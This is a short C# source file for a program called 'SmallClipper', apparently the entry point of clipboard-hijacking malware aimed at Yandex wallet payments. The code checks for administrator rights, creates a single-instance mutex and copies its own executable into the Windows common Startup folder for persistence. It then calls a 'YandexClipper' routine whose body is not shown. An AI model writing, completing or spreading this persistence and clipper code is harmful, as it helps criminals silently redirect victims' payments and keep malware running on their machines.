
using System.Security.Principal;
using System.Security.AccessControl;
using System.Threading;
using System;
using System.Diagnostics;
using System.IO;
namespace SmallClipper{
    class Program
    {
        static void Main()
        {
            bool autorun = true; //change if you need
            bool isAdmin = new WindowsPrincipal(WindowsIdentity.GetCurrent())
                .IsInRole(WindowsBuiltInRole.Administrator);
            if (isAdmin == false)
            {
                Environment.Exit(0);
            }
            var mutex = new System.Threading.Mutex(true, "Thelastclipper", out bool createdNew);
            if (!createdNew) return;
            if (autorun == true)
            {
                string self = Process.GetCurrentProcess().MainModule.FileName;
                string dest = Path.Combine(
                    Environment.GetFolderPath(Environment.SpecialFolder.CommonStartup),
                    Path.GetFileName(self)
                );
                File.Copy(self, dest, overwrite: true);
            }
            ///Logic
            bool yandex_wallet = true;
            if (yandex_wallet == true)
            {
                var yandexclipper = new YandexWallet();
                yandexclipper.YandexClipper();
            }
            
        }
    }
}